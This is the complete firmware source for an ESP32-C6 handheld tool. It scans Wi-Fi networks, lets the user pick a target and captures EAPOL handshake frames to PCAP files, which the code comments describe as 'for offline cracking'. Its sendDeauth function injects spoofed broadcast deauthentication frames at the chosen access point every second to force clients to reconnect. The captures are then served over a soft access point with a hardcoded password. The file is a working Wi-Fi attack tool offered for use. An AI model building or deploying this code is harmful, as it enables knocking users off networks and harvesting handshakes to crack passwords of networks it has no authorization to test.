#include <Arduino_GFX_Library.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <SD.h>
#include <LittleFS.h>
#include <SPI.h>
#include <WebServer.h>
#include "web_interface.h"

// --- HARDWARE CONFIGURATION (Waveshare ESP32-C6-LCD-1.47) ---
#define TFT_MOSI 6
#define TFT_SCLK 7
#define TFT_CS 14
#define TFT_DC 15
#define TFT_RST 23
#define TFT_BL 22
#define BUTTON_PIN 9

// --- SD CARD PINS ---
#define SD_SCLK 18
#define SD_MISO 19
#define SD_MOSI 20
#define SD_CS 5

// --- DISPLAY SETTINGS ---
#define SCREEN_W 320
#define SCREEN_H 172
#define HEADER_H 24
#define FOOTER_H 20

// --- COLORS (RGB565) ---
#define C_BLACK   0x0000
#define C_WHITE   0xFFFF
#define C_GREEN   0x07E0
#define C_RED     0xF800
#define C_CYAN    0x07FF
#define C_YELLOW  0xFFE0
#define C_ORANGE  0xFD20
#define C_GREY    0x4208
#define C_LGREY   0xBDF7
#define C_MAGENTA 0xF81F
#define C_DARK_BG 0x10A2

// --- OBJECTS ---
Arduino_DataBus *bus = new Arduino_ESP32SPI(TFT_DC, TFT_CS, TFT_SCLK, TFT_MOSI, -1);
Arduino_GFX *gfx = new Arduino_ST7789(bus, TFT_RST, 1, true, 172, 320, 34, 0, 34, 0);
WebServer server(80);

// --- STORAGE ---
fs::FS *activeFS = &SD;
bool usingSD = false;
String storageName = "NONE";

// --- PCAP CONFIG ---
#define PCAP_MAGIC 0xa1b2c3d4
#define LINKTYPE_80211 105
struct __attribute__((packed)) pcap_global_header {
  uint32_t magic_number;
  uint16_t version_major;
  uint16_t version_minor;
  int32_t thiszone;
  uint32_t sigfigs;
  uint32_t snaplen;
  uint32_t network;
};

struct __attribute__((packed)) pcap_packet_header {
  uint32_t ts_sec;
  uint32_t ts_usec;
  uint32_t incl_len;
  uint32_t orig_len;
};

// --- RING BUFFER FOR PACKET CAPTURE ---
// ESP32-C6 has ~512KB SRAM. We can afford a decent buffer.
#define RX_BUF_SIZE 32768
uint8_t *rxBuffer = nullptr;
volatile uint32_t rxHead = 0;
volatile uint32_t rxTail = 0;
volatile bool bufferOverflow = false;
volatile uint32_t droppedPackets = 0;

File pcapFile;
String pcapFileName = "";
String targetSSID = "";
int targetChannel = 1;
uint8_t targetBSSID[6] = {0,0,0,0,0,0};
bool hasTargetBSSID = false;

// --- STATE VARIABLES ---
volatile uint32_t packetCount = 0;
volatile uint32_t eapolCount = 0;
volatile uint32_t totalSize = 0;
bool handshake[4] = {false, false, false, false};

#define MAX_LOG_LINES 6
String terminalLogs[MAX_LOG_LINES];
bool newLogAvailable = false;

enum State {
  WIFI_SCAN,
  WIFI_SELECT,
  SNIFFING,
  WEB_SERVER
};
State currentState = WIFI_SCAN;
bool needsRedraw = true;

// --- BUTTON DEBOUNCE ---
int buttonState = HIGH;
int lastButtonState = HIGH;
unsigned long lastDebounceTime = 0;
int clickCount = 0;
unsigned long lastClickTime = 0;

int networkCount = 0;
int selectedIndex = 0;
uint32_t lastUpdateMillis = 0;
uint32_t lastDrawPacketCount = 0;

// --- DEAUTH CONFIG ---
unsigned long lastDeauthTime = 0;
const int DEAUTH_INTERVAL = 1000; // Send deauth every 1 second if enabled
bool deauthEnabled = false;

// --- FUNCTION PROTOTYPES ---
void handleButton();
void onSingleClick();
void onDoubleClick();
void scanNetworks();
void startSniffing();
void stopSniffingAndStartWeb();
void drawWiFiList();
void updateSnifferScreen();
void processBufferAndWrite();
void sendDeauth();
void addLog(String msg);
String formatBytes(uint32_t bytes);

// --- INTERRUPT HANDLER (ZERO COPY TO RING BUFFER) ---
void IRAM_ATTR wifi_promiscuous_rx(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (currentState != SNIFFING) return;

    // Filter controls
    // We want Data (specifically EAPOL) and maybe Beacon/ProbeResponse for tracking
    // But for EAPOL capture, we primarily need Data frames.

    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    uint8_t* payload = pkt->payload;
    uint32_t len = pkt->rx_ctrl.sig_len;

    // Quick filtering: EAPOL usually > 35 bytes
    bool keep = false;

    // Check for EAPOL (EtherType 0x888E)
    // LLC/SNAP header is 8 bytes usually.
    // Frame Control (2) + Duration (2) + Addr1 (6) + Addr2 (6) + Addr3 (6) + Seq (2) = 24 bytes MAC Header
    // Then LLC/SNAP.
    // However, promiscuous mode payload usually starts at MAC header.
    // EAPOL patterns:
    // Type/Subtype: Data (0x08) or QoS Data (0x88)
    // We look for 0x88 0x8E in the body.

    // Basic heuristics for performance:
    // Only capture Data frames or QoS Data frames
    uint8_t frame_ctrl = payload[0];
    uint8_t type_code = (frame_ctrl >> 2) & 0x03;
    uint8_t subtype = (frame_ctrl >> 4) & 0xF;

    if (type_code == 2) { // DATA frame
        keep = true; // Keep all data for offline cracking (PMKID, etc)
    }
    // Keep beacons? Maybe for refreshing channel info, but fills buffer fast.
    // Let's only keep DATA frames to prioritize EAPOL.

    if (!keep) return;

    uint32_t nextHead = (rxHead + len + 4) % RX_BUF_SIZE;
    if (nextHead == rxTail) {
        droppedPackets++;
        bufferOverflow = true;
        return;
    }

    // Write Length (2 bytes) + Timestamp (optional, we use system time in main loop)
    // Actually PCAP needs timestamp. Better to capture microseconds here if possible.
    // For simplicity and speed, we will just store Length (2 bytes) + Payload.
    // Timestamp will be approximate in main loop (write time).

    // Store Length
    rxBuffer[rxHead] = (len >> 8) & 0xFF;
    rxBuffer[(rxHead + 1) % RX_BUF_SIZE] = len & 0xFF;

    // Store Payload
    // Optimized memcpy for ring buffer (Split into at most 2 chunks)
    uint32_t idx = (rxHead + 2) % RX_BUF_SIZE;
    uint32_t first_chunk = len;
    uint32_t second_chunk = 0;

    if (idx + len > RX_BUF_SIZE) {
        first_chunk = RX_BUF_SIZE - idx;
        second_chunk = len - first_chunk;
    }

    memcpy(&rxBuffer[idx], payload, first_chunk);
    if (second_chunk > 0) {
        memcpy(&rxBuffer[0], payload + first_chunk, second_chunk);
    }

    rxHead = (idx + len) % RX_BUF_SIZE; // Update Head

    // Check EAPOL for UI feedback
    // Scan payload for 0x88 0x8E
    bool isEAPOL = false;
    if (len > 30) {
        for (int i = 24; i < min((uint32_t)len - 1, (uint32_t)80); i++) {
            if (payload[i] == 0x88 && payload[i+1] == 0x8E) {
                isEAPOL = true;
                break;
            }
        }
    }

    if (isEAPOL) {
        eapolCount++;
        // Try to determine handshake number (rough guess based on size/order)
        // This is purely for UI visualization, accurate analysis happens offline.
        if (!handshake[0]) handshake[0] = true;
        else if (!handshake[1] && handshake[0]) handshake[1] = true;
        else if (!handshake[2] && handshake[1]) handshake[2] = true;
        else if (!handshake[3] && handshake[2]) handshake[3] = true;
    }

    packetCount++;
    totalSize += len;
}

// --- SETUP ---
void setup() {
    Serial.begin(115200);

    // Pin Init
    pinMode(BUTTON_PIN, INPUT_PULLUP);
    pinMode(TFT_BL, OUTPUT);
    digitalWrite(TFT_BL, HIGH);

    // Display Init
    gfx->begin();
    gfx->fillScreen(C_BLACK);
    gfx->setRotation(1);

    // Banner
    gfx->setTextColor(C_CYAN);
    gfx->setTextSize(2);
    gfx->setCursor(60, 60);
    gfx->print("SYSTEM BOOT");
    gfx->setTextSize(1);
    gfx->setCursor(60, 90);
    gfx->print("WAVESHARE C6 | 1.47\"");

    // Allocate Ring Buffer
    rxBuffer = (uint8_t*)malloc(RX_BUF_SIZE);
    if (!rxBuffer) {
        gfx->setTextColor(C_RED);
        gfx->setCursor(10, 110);
        gfx->print("RAM ALLOC FAILED!");
        while(1);
    }

    delay(1000);

    // Storage Init
    gfx->fillScreen(C_BLACK);
    gfx->setCursor(10, 20);
    gfx->setTextColor(C_WHITE);
    gfx->println("Mounting Storage...");

    SPIClass* sd_spi = new SPIClass(FSPI);
    sd_spi->begin(SD_SCLK, SD_MISO, SD_MOSI, SD_CS);
    pinMode(SD_CS, OUTPUT);
    digitalWrite(SD_CS, HIGH);

    if (SD.begin(SD_CS, *sd_spi, 80000000)) { // High speed SD
        activeFS = &SD;
        usingSD = true;
        storageName = "SD CARD";
        gfx->println("SD Mount: OK");
    } else {
        gfx->println("SD Mount: FAIL");
        gfx->println("Trying Internal (LittleFS)...");
        if (LittleFS.begin(true)) {
            activeFS = &LittleFS;
            usingSD = false;
            storageName = "INTERNAL";
            gfx->println("LittleFS: OK");
        } else {
            storageName = "NO STORAGE";
            gfx->setTextColor(C_RED);
            gfx->println("CRITICAL: NO STORAGE");
        }
    }

    delay(1000);
    scanNetworks();
}

// --- LOOP ---
void loop() {
    handleButton();

    if (currentState == WEB_SERVER) {
        server.handleClient();
        return;
    }

    if (currentState == SNIFFING) {
        processBufferAndWrite(); // Heavy lifting

        // Deauth injection
        if (deauthEnabled && hasTargetBSSID && (millis() - lastDeauthTime > DEAUTH_INTERVAL)) {
            sendDeauth();
            lastDeauthTime = millis();
        }

        if (millis() - lastUpdateMillis > 100) {
            updateSnifferScreen();
            lastUpdateMillis = millis();
        }
    }

    if (needsRedraw) {
        if (currentState == WIFI_SELECT) drawWiFiList();
        needsRedraw = false;
    }
}

// --- LOGIC: BUTTON ---
void handleButton() {
    int reading = digitalRead(BUTTON_PIN);
    if (reading != lastButtonState) lastDebounceTime = millis();

    if ((millis() - lastDebounceTime) > 50) {
        if (reading != buttonState) {
            buttonState = reading;
            if (buttonState == LOW) {
                clickCount++;
                lastClickTime = millis();
            }
        }
    }
    lastButtonState = reading;

    if (clickCount > 0 && (millis() - lastClickTime > 300)) {
        if (clickCount == 1) onSingleClick();
        else if (clickCount >= 2) onDoubleClick();
        clickCount = 0;
    }
}

void onSingleClick() {
    if (currentState == WIFI_SELECT) {
        selectedIndex++;
        if (selectedIndex >= networkCount) selectedIndex = 0;
        needsRedraw = true;
    } else if (currentState == SNIFFING) {
        // Toggle Deauth on single click during sniffing
        deauthEnabled = !deauthEnabled;
        addLog(deauthEnabled ? "DEAUTH: ACTIVE" : "DEAUTH: OFF");
        updateSnifferScreen();
    }
}

void onDoubleClick() {
    if (currentState == WIFI_SELECT && networkCount > 0) {
        targetSSID = WiFi.SSID(selectedIndex);
        targetChannel = WiFi.channel(selectedIndex);

        // Capture BSSID
        uint8_t* bssid = WiFi.BSSID(selectedIndex);
        memcpy(targetBSSID, bssid, 6);
        hasTargetBSSID = true;

        startSniffing();
    } else if (currentState == SNIFFING) {
        stopSniffingAndStartWeb();
    } else if (currentState == WEB_SERVER) {
        ESP.restart();
    }
}

// --- LOGIC: FUNCTIONS ---
void scanNetworks() {
    currentState = WIFI_SELECT;
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();

    gfx->fillScreen(C_BLACK);
    gfx->setTextColor(C_CYAN);
    // Fixed: PAD_X undefined error
    gfx->setCursor(20, 80);
    gfx->setTextSize(2);
    gfx->println("SCANNING...");

    networkCount = WiFi.scanNetworks();
    selectedIndex = 0;
    needsRedraw = true;
}

void startSniffing() {
    currentState = SNIFFING;
    packetCount = 0;
    totalSize = 0;
    eapolCount = 0;
    droppedPackets = 0;
    deauthEnabled = false;
    memset(handshake, 0, sizeof(handshake));
    for(int i=0; i<MAX_LOG_LINES; i++) terminalLogs[i] = "";

    // Filename generation
    String cleanSSID = targetSSID;
    cleanSSID.replace(" ", "_");
    String safeSSID = "";
    for(unsigned int i=0; i<cleanSSID.length(); i++) {
        if(isalnum(cleanSSID[i]) || cleanSSID[i]=='_') safeSSID += cleanSSID[i];
    }
    if(safeSSID.length() > 8) safeSSID = safeSSID.substring(0, 8);
    if(safeSSID.length() == 0) safeSSID = "dump";

    int i = 0;
    do {
        pcapFileName = "/" + safeSSID + "_" + String(i) + ".pcap";
        i++;
    } while (activeFS->exists(pcapFileName));

    pcapFile = activeFS->open(pcapFileName, FILE_WRITE);
    if (pcapFile) {
        pcap_global_header header = {PCAP_MAGIC, 2, 4, 0, 0, 65535, LINKTYPE_80211};
        pcapFile.write((uint8_t*)&header, sizeof(header));
    }

    // Init Ring Buffer
    rxHead = 0;
    rxTail = 0;

    // Promiscuous Setup
    wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_ALL }; // Capture everything
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&wifi_promiscuous_rx);
    esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);

    // Draw initial UI
    gfx->fillScreen(C_BLACK);

    // Header
    gfx->fillRect(0, 0, SCREEN_W, HEADER_H, C_DARK_BG);
    gfx->drawFastHLine(0, HEADER_H, SCREEN_W, C_CYAN);

    gfx->setTextColor(C_WHITE);
    gfx->setTextSize(1);
    gfx->setCursor(5, 8);
    gfx->print("TGT: "); gfx->print(targetSSID.substring(0, 10));
    gfx->setCursor(180, 8);
    gfx->print("CH:"); gfx->print(targetChannel);

    // Footer
    gfx->drawFastHLine(0, SCREEN_H - FOOTER_H, SCREEN_W, C_CYAN);
    gfx->setCursor(5, SCREEN_H - 14);
    gfx->print("DBL-CLICK: STOP/WEB");

    addLog("SNIFFER STARTED");
    addLog("FILE: " + pcapFileName);
}

void processBufferAndWrite() {
    if (!pcapFile) return;

    // Process as many packets as available
    while (rxTail != rxHead) {
        // Read Length
        uint8_t h = rxBuffer[rxTail];
        uint8_t l = rxBuffer[(rxTail + 1) % RX_BUF_SIZE];
        uint32_t len = (h << 8) | l;

        rxTail = (rxTail + 2) % RX_BUF_SIZE;

        // Read Payload into a temp buffer for writing
        // Since SD writes are block-based, writing byte-by-byte is slow.
        // We aggregate the packet into a stack buffer then write once.
        uint8_t tempBuf[512]; // Max WiFi packet is ~2300, but normal data frames can be large.
        // Wait, standard MTU 1500.
        // We should handle fragmentation if packet > 512.
        // Or just allocate a large enough buffer on stack?
        // ESP32 stack size is configurable but ~4-8KB usually per task.
        // Let's alloc 2500 bytes to be safe.
        static uint8_t pktBuf[2500];

        if (len > 2500) len = 2500; // Truncate if weirdly huge

        for (uint32_t i = 0; i < len; i++) {
            pktBuf[i] = rxBuffer[rxTail];
            rxTail = (rxTail + 1) % RX_BUF_SIZE;
        }

        // Write PCAP Packet Header
        pcap_packet_header hdr;
        unsigned long now = micros();
        hdr.ts_sec = now / 1000000;
        hdr.ts_usec = now % 1000000;
        hdr.incl_len = len;
        hdr.orig_len = len;

        pcapFile.write((uint8_t*)&hdr, sizeof(hdr));
        pcapFile.write(pktBuf, len);
    }
}

void sendDeauth() {
    // Construct raw Deauth frame
    // Format:
    // Frame Control (2) | Duration (2) | DA (6) | SA (6) | BSSID (6) | Seq (2) | Reason (2)
    uint8_t packet[26];

    packet[0] = 0xC0; // Type: Management, Subtype: Deauth
    packet[1] = 0x00;

    packet[2] = 0x3A; // Duration
    packet[3] = 0x01;

    // DA (Destination Address) - Broadcast
    memset(&packet[4], 0xFF, 6);

    // SA (Source Address) - AP BSSID
    memcpy(&packet[10], targetBSSID, 6);

    // BSSID - AP BSSID
    memcpy(&packet[16], targetBSSID, 6);

    // Sequence Number (0)
    packet[22] = 0x00;
    packet[23] = 0x00;

    // Reason Code (7 = Class 3 frame received from nonassociated STA)
    packet[24] = 0x07;
    packet[25] = 0x00;

    // Send
    esp_wifi_80211_tx(WIFI_IF_STA, packet, sizeof(packet), true);

    // Also send a directed one to a random MAC?
    // Usually broadcast deauth works for everyone.

    addLog(">> DEAUTH SENT");
}

void stopSniffingAndStartWeb() {
    esp_wifi_set_promiscuous(false);
    if (pcapFile) {
        pcapFile.close();
    }
    currentState = WEB_SERVER;

    gfx->fillScreen(C_BLACK);
    gfx->setTextColor(C_GREEN);
    gfx->setTextSize(2);
    gfx->setCursor(20, 20);
    gfx->println("WEB MODE ACTIVE");

    WiFi.softAP("EAPOL_MANAGER", "12345678");

    gfx->setTextSize(1);
    gfx->setTextColor(C_WHITE);
    gfx->setCursor(20, 60);
    gfx->println("SSID: EAPOL_MANAGER");
    gfx->println("PASS: 12345678");
    gfx->println("IP:   192.168.4.1");

    server.on("/", []() {
        String html = FPSTR(index_html);
        String fileList = "";

        File root = activeFS->open("/");
        File file = root.openNextFile();
        while(file){
            if(!file.isDirectory()){
                String fname = file.name();
                if (fname.endsWith(".pcap")) {
                    String urlName = fname;
                    if (!urlName.startsWith("/")) urlName = "/" + urlName;

                    fileList += "<tr>";
                    fileList += "<td>" + fname + "</td>";
                    fileList += "<td>" + formatBytes(file.size()) + "</td>";
                    fileList += "<td>";
                    fileList += "<a href='/download?file=" + urlName + "' class='btn btn-dl'>DL</a> ";
                    fileList += "<button onclick=\"renameFile('" + fname + "')\" class='btn btn-ren'>REN</button> ";
                    fileList += "<button onclick=\"deleteFile('" + fname + "')\" class='btn btn-del'>DEL</button>";
                    fileList += "</td></tr>";
                }
            }
            file = root.openNextFile();
        }
        html.replace("<!-- Files will be injected here -->", fileList);

        String stInfo = storageName;
        if (usingSD) {
            stInfo += " | Used: " + String(SD.usedBytes() / (1024*1024)) + "MB / " + String(SD.totalBytes() / (1024*1024)) + "MB";
        } else {
             stInfo += " | Used: " + String(LittleFS.usedBytes() / (1024*1024)) + "MB / " + String(LittleFS.totalBytes() / (1024*1024)) + "MB";
        }
        html.replace("Loading storage info...", stInfo);

        server.send(200, "text/html", html);
    });

    server.on("/download", []() {
        if(server.hasArg("file")) {
            String f = server.arg("file");
            if (!f.startsWith("/")) f = "/" + f;
            if(activeFS->exists(f)) {
                File d = activeFS->open(f, "r");
                server.streamFile(d, "application/octet-stream");
                d.close();
            } else {
                server.send(404, "text/plain", "File Not Found");
            }
        }
    });

    server.on("/delete", []() {
        if(server.hasArg("file")) {
            String f = server.arg("file");
            if (!f.startsWith("/")) f = "/" + f;
            if(activeFS->exists(f)) {
                activeFS->remove(f);
                server.sendHeader("Location", "/");
                server.send(303);
            } else {
                server.send(404, "text/plain", "Failed");
            }
        }
    });

    server.on("/rename", []() {
        if(server.hasArg("old") && server.hasArg("new")) {
            String o = server.arg("old");
            String n = server.arg("new");
            if(!o.startsWith("/")) o = "/" + o;
            if(!n.startsWith("/")) n = "/" + n;
            if(!n.endsWith(".pcap")) n += ".pcap";

            if(activeFS->exists(o)) {
                activeFS->rename(o, n);
                server.sendHeader("Location", "/");
                server.send(303);
            }
        }
    });

    server.on("/exit", []() {
        ESP.restart();
    });

    server.begin();
}

// --- UI HELPERS ---
String formatBytes(uint32_t bytes) {
    if (bytes < 1024) return String(bytes) + " B";
    else if (bytes < 1048576) return String(bytes / 1024.0, 1) + " KB";
    else return String(bytes / 1048576.0, 1) + " MB";
}

void addLog(String msg) {
    for(int i=0; i<MAX_LOG_LINES-1; i++) terminalLogs[i] = terminalLogs[i+1];
    terminalLogs[MAX_LOG_LINES-1] = msg;
    newLogAvailable = true;
}

void drawWiFiList() {
    gfx->fillScreen(C_BLACK);

    // Header
    gfx->fillRect(0, 0, SCREEN_W, HEADER_H, C_DARK_BG);
    gfx->drawFastHLine(0, HEADER_H, SCREEN_W, C_MAGENTA);
    gfx->setTextColor(C_WHITE);
    gfx->setTextSize(1);
    gfx->setCursor(5, 8);
    gfx->print("SELECT TARGET");

    if (networkCount == 0) {
        gfx->setCursor(20, 60);
        gfx->setTextColor(C_RED);
        gfx->println("NO NETWORKS");
        return;
    }

    // Card Style List Item
    int cardY = 40;
    int cardH = 80;
    int cardW = SCREEN_W - 40;
    int cardX = 20;

    gfx->drawRect(cardX, cardY, cardW, cardH, C_CYAN);
    gfx->fillRect(cardX+1, cardY+1, cardW-2, cardH-2, 0x18E3); // Darker Cyan

    gfx->setCursor(cardX + 10, cardY + 15);
    gfx->setTextColor(C_YELLOW);
    gfx->setTextSize(2);
    String ssid = WiFi.SSID(selectedIndex);
    if(ssid.length() > 14) gfx->setTextSize(1);
    gfx->println(ssid);

    gfx->setTextSize(1);
    gfx->setCursor(cardX + 10, cardY + 45);
    gfx->setTextColor(C_LGREY);
    gfx->print("CH: "); gfx->print(WiFi.channel(selectedIndex));
    gfx->print("  RSSI: "); gfx->print(WiFi.RSSI(selectedIndex));

    // Encryption Type
    gfx->setCursor(cardX + 10, cardY + 60);
    wifi_auth_mode_t enc = WiFi.encryptionType(selectedIndex);
    String encStr = "OPEN";
    if (enc == WIFI_AUTH_WEP) encStr = "WEP";
    else if (enc == WIFI_AUTH_WPA_PSK) encStr = "WPA";
    else if (enc == WIFI_AUTH_WPA2_PSK) encStr = "WPA2";
    else if (enc == WIFI_AUTH_WPA_WPA2_PSK) encStr = "WPA/WPA2";
    else if (enc == WIFI_AUTH_WPA3_PSK) encStr = "WPA3";

    gfx->print("SEC: "); gfx->print(encStr);

    // Footer
    gfx->drawFastHLine(0, SCREEN_H - FOOTER_H, SCREEN_W, C_MAGENTA);
    gfx->setCursor(5, SCREEN_H - 14);
    gfx->setTextColor(C_WHITE);
    gfx->print("BTN: NEXT | DBL: SELECT");
}

void updateSnifferScreen() {
    // We only update parts that change to avoid flicker
    // Status Area
    gfx->fillRect(0, 30, SCREEN_W, 100, C_BLACK);

    // Packet Counter (Big)
    gfx->setTextSize(3);
    gfx->setTextColor(C_WHITE);
    gfx->setCursor(20, 40);
    gfx->print(packetCount);

    gfx->setTextSize(1);
    gfx->setTextColor(C_GREY);
    gfx->setCursor(20, 70);
    gfx->print("PACKETS");

    // Size
    gfx->setCursor(140, 50);
    gfx->setTextColor(C_CYAN);
    gfx->print("SIZE: "); gfx->print(formatBytes(totalSize));

    // Dropped
    gfx->setCursor(140, 65);
    gfx->setTextColor(bufferOverflow ? C_RED : C_GREEN);
    gfx->print("DROP: "); gfx->print(droppedPackets);

    // Handshakes
    gfx->setCursor(20, 90);
    gfx->setTextColor(C_YELLOW);
    gfx->print("EAPOL: "); gfx->print(eapolCount);

    // Deauth Status
    gfx->setCursor(140, 90);
    gfx->setTextColor(deauthEnabled ? C_RED : C_GREY);
    gfx->print(deauthEnabled ? "DEAUTH: ON" : "DEAUTH: OFF");

    // Handshake Indicators (4-way)
    int bx = 20, by = 110, bw = 30, bh = 20, gap = 5;
    for(int i=0; i<4; i++) {
        uint16_t color = handshake[i] ? C_GREEN : C_GREY;
        gfx->fillRect(bx + (i*(bw+gap)), by, bw, bh, color);
        gfx->drawRect(bx + (i*(bw+gap)), by, bw, bh, C_WHITE);
        gfx->setTextColor(C_BLACK);
        gfx->setCursor(bx + (i*(bw+gap)) + 10, by + 5);
        gfx->print(i+1);
    }

    // Terminal Log (Bottom Overlay)
    if (newLogAvailable) {
        int logY = SCREEN_H - FOOTER_H - (MAX_LOG_LINES * 10) - 5;
        // Clear log area
        // gfx->fillRect(160, logY, 160, MAX_LOG_LINES * 10, C_BLACK);
        // Better: Just draw over.

        gfx->setTextSize(1);
        for(int i=0; i<MAX_LOG_LINES; i++) {
            gfx->setCursor(180, logY + (i*10));
            gfx->setTextColor(C_LGREY);
            if (terminalLogs[i].indexOf("EAPOL") >= 0) gfx->setTextColor(C_GREEN);
            if (terminalLogs[i].indexOf("DEAUTH") >= 0) gfx->setTextColor(C_RED);

            // Clear line background before print
            gfx->fillRect(180, logY + (i*10), 140, 8, C_BLACK);
            gfx->print(terminalLogs[i]);
        }
        newLogAvailable = false;
    }
}
